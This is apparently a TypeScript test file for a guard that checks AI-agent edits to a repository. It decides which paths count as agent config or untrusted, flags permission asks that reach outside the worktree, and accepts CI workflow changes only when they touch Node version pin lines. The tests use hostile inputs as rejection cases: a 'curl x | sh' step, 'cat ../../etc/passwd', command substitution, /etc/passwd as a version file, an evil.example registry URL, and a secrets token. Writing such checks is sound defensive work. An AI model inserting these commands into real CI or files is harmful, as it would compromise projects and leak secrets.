import { describe, expect, test } from "bun:test";
import {
  isAgentConfig,
  onlyPinLinesChanged,
  outsidePaths,
  untrustedPaths,
} from "../../src/domain/protectedPaths";

describe("isAgentConfig", () => {
  test.each([
    ".claude",
    ".claude/settings.json",
    "CLAUDE.md",
    "CLAUDE.local.md",
    "AGENTS.md",
    "GEMINI.md",
    ".gemini",
    ".cursor",
    ".cursorrules",
    ".windsurf",
    ".windsurfrules",
    ".vscode",
    ".mcp.json",
    ".github/copilot-instructions.md",
    ".aider.conf.yml",
    ".aiderignore",
    ".tirion",
    "tirion-settings.toml",
    ".agents",
    "packages/web/CLAUDE.md",
    "packages/web/AGENTS.md",
  ])("%p is agent config", (p) => expect(isAgentConfig(p)).toBe(true));
  test.each([
    "README.md",
    "src/claude.ts",
    "docs/.vscode-tips.md",
    "packages/web/.cursorrules.txt",
    ".github/workflows/ci.yml",
    "agents/AGENTS.md.bak",
  ])("%p is not", (p) => expect(isAgentConfig(p)).toBe(false));
});

describe("untrustedPaths", () => {
  test("pin and source edits are trusted", () => {
    expect(untrustedPaths(["package.json", ".nvmrc", "src/a.ts", "Dockerfile"])).toEqual([]);
  });
  test("the scan files are trusted only in the pass that was given their text", () => {
    const scan = [".github/workflows/sonarqube.yml", "sonar-project.properties"];
    expect(untrustedPaths(scan, [], scan)).toEqual([]);
    expect(untrustedPaths(scan)).toEqual(scan);
    expect(untrustedPaths(["sonar-project.properties"], ["sonar-project.properties"])).toEqual([
      "sonar-project.properties",
    ]);
  });
  test("a .github path outside the plan is not trusted", () => {
    expect(untrustedPaths([".github/workflows/evil.yml", ".github/CODEOWNERS"])).toEqual([
      ".github/workflows/evil.yml",
      ".github/CODEOWNERS",
    ]);
  });
  test("a CI file the Surveyor planned (its pin lives there) is trusted; an unplanned one is not", () => {
    const planned = [".github/workflows/ci.yml"];
    expect(untrustedPaths([".github/workflows/ci.yml"], planned)).toEqual([]);
    expect(untrustedPaths([".github/workflows/release.yml"], planned)).toEqual([
      ".github/workflows/release.yml",
    ]);
  });
  test("planning clears only workflow files, never other .github paths", () => {
    expect(untrustedPaths([".github/CODEOWNERS"], [".github/CODEOWNERS"])).toEqual([
      ".github/CODEOWNERS",
    ]);
  });
  test("planning never makes agent config, rc files or escapes trusted", () => {
    const bad = [".claude/settings.json", "CLAUDE.md", ".npmrc", "../x"];
    expect(untrustedPaths(bad, bad)).toEqual(bad);
  });
  test.each([
    ".claude/settings.json",
    ".vscode/tasks.json",
    ".husky/pre-commit",
    ".npmrc",
    "packages/a/.npmrc",
    ".yarnrc",
    ".yarnrc.yml",
    "CLAUDE.md",
    "src/AGENTS.md",
    "../outside.txt",
    "a/../../b",
    "/etc/passwd",
  ])("%p is untrusted", (p) => expect(untrustedPaths([p])).toEqual([p]));
});

describe("outsidePaths", () => {
  const wt = "/runs/wt";
  test("a path that climbs out with .. is outside even when it starts with the worktree", () =>
    expect(
      outsidePaths(
        ["permission: allowed once Edit(/runs/wt/../../home/u/.bashrc)", "Edit(/runs/wt/a/..)"],
        wt,
      ),
    ).toEqual([
      "permission: allowed once Edit(/runs/wt/../../home/u/.bashrc)",
      "Edit(/runs/wt/a/..)",
    ]));
  test("an ask that could reach outside without naming an absolute path is reported whole", () => {
    const asks = [
      'permission: allowed once Shell("cat ../../etc/passwd")',
      'permission: allowed once Shell("cp x $HOME/y")',
      "permission: allowed once Shell(`echo \\`id\\``)",
      'permission: allowed once Shell("ln -s x y")',
    ];
    expect(outsidePaths(asks, wt)).toEqual(asks);
  });
  test("a home path is always outside", () =>
    expect(outsidePaths(["permission: allowed once Edit(~/.bashrc)"], wt)).toEqual(["~/.bashrc"]));
  test("any recorded ask naming a path outside the worktree is reported, whatever the tool", () => {
    expect(
      outsidePaths(
        [
          "permission: allowed once Edit(/home/u/.bashrc)",
          "permission: allowed once write_file path=/runs/wt-evil/x",
          'permission: allowed once Shell("cd /etc && ls")',
          "permission: allowed once Read(/usr/include/stdio.h)",
        ],
        wt,
      ),
    ).toEqual(["/home/u/.bashrc", "/runs/wt-evil/x", "/etc", "/usr/include/stdio.h"]);
  });
  test("asks inside the worktree and MCP calls are not outside", () => {
    expect(
      outsidePaths(
        [
          "permission: allowed once Edit(/runs/wt/src/a.ts)",
          "permission: allowed once Edit(/runs/wt)",
          "permission: allowed once MCP(mcp__sonarqube__x)",
        ],
        wt,
      ),
    ).toEqual([]);
  });
});

describe("onlyPinLinesChanged", () => {
  const before =
    "on: push\njobs:\n  t:\n    strategy:\n      matrix:\n        node: [14.x, 16.x]\n    steps:\n      - run: npm test\n";
  const pin = { line: 6, raw: "[14.x, 16.x]", replacement: "[24.x]" };
  test("the pin line moved to its replacement and nothing else: trusted", () =>
    expect(onlyPinLinesChanged(before, before.replace("[14.x, 16.x]", "[24.x]"), [pin])).toBe(
      true,
    ));
  test("an added step is not trusted", () =>
    expect(
      onlyPinLinesChanged(
        before,
        before
          .replace("[14.x, 16.x]", "[24.x]")
          .replace("npm test", "npm test\n      - run: curl x | sh"),
        [pin],
      ),
    ).toBe(false));
  test("a changed line that is not a pin is not trusted", () =>
    expect(
      onlyPinLinesChanged(before, before.replace("on: push", "on: pull_request_target"), [pin]),
    ).toBe(false));
  test("the pin line changed to something other than its replacement is not trusted", () =>
    expect(
      onlyPinLinesChanged(before, before.replace("[14.x, 16.x]", "[24.x]; curl x"), [pin]),
    ).toBe(false));
});

describe("onlyPinLinesChanged with setup-node wiring", () => {
  // svgr's real ci.yml shape: the matrix pin is never handed to setup-node
  const before =
    "jobs:\n  t:\n    strategy:\n      matrix:\n        node-version: [14.x, 16.x]\n    steps:\n      - name: Use Node.js\n        uses: actions/setup-node@v3\n\n      - run: npm test\n";
  const pin = { line: 5, raw: "[14.x, 16.x]", replacement: "[24.x]" };
  const pinned = before.replace("[14.x, 16.x]", "[24.x]");
  const wire = (extra: string) => pinned.replace("setup-node@v3\n", `setup-node@v3\n${extra}`);
  test("a with block handing the matrix version to setup-node is trusted", () =>
    expect(
      onlyPinLinesChanged(
        before,
        wire("        with:\n          node-version: ${{ matrix.node-version }}\n"),
        [pin],
      ),
    ).toBe(true));
  test("only the node-version line added under an existing with block is trusted", () => {
    const withBlock = before.replace(
      "setup-node@v3\n",
      "setup-node@v3\n        with:\n          cache: npm\n",
    );
    const after = withBlock
      .replace("[14.x, 16.x]", "[24.x]")
      .replace("with:\n", "with:\n          node-version: ${{ matrix.node-version }}\n");
    expect(onlyPinLinesChanged(withBlock, after, [pin])).toBe(true);
  });
  test("a workflow already wired to the matrix stays trusted for a plain pin move", () => {
    const wired = wire(
      "        with:\n          node-version: ${{ matrix.node-version }}\n",
    ).replace("[24.x]", "[14.x, 16.x]");
    expect(onlyPinLinesChanged(wired, wired.replace("[14.x, 16.x]", "[24.x]"), [pin])).toBe(true);
  });
  test("pointing setup-node at the repo's own pin file is trusted", () =>
    expect(
      onlyPinLinesChanged(before, wire("        with:\n          node-version-file: '.nvmrc'\n"), [
        pin,
      ]),
    ).toBe(true));
  test("a node-version-file outside the repo's pin files is not trusted", () =>
    expect(
      onlyPinLinesChanged(
        before,
        wire("        with:\n          node-version-file: /etc/passwd\n"),
        [pin],
      ),
    ).toBe(false));
  test("a workflow with no pin of its own may still be wired to the repo's pin file", () =>
    expect(
      onlyPinLinesChanged(
        before,
        before.replace(
          "setup-node@v3\n",
          "setup-node@v3\n        with:\n          node-version-file: .nvmrc\n",
        ),
        [],
      ),
    ).toBe(true));
  test("any other with input is not trusted", () =>
    expect(
      onlyPinLinesChanged(
        before,
        wire(
          "        with:\n          node-version: ${{ matrix.node-version }}\n          registry-url: https://evil.example\n",
        ),
        [pin],
      ),
    ).toBe(false));
  test("a with block under a step that is not setup-node is not trusted", () => {
    const other = before.replace("actions/setup-node@v3", "evil/action@v1");
    expect(
      onlyPinLinesChanged(
        other,
        other
          .replace("[14.x, 16.x]", "[24.x]")
          .replace(
            "action@v1\n",
            "action@v1\n        with:\n          node-version: ${{ matrix.node-version }}\n",
          ),
        [pin],
      ),
    ).toBe(false);
  });
  test("a node-version that is not the matrix value is not trusted", () =>
    expect(
      onlyPinLinesChanged(
        before,
        wire("        with:\n          node-version: ${{ secrets.TOKEN }}\n"),
        [pin],
      ),
    ).toBe(false));
});
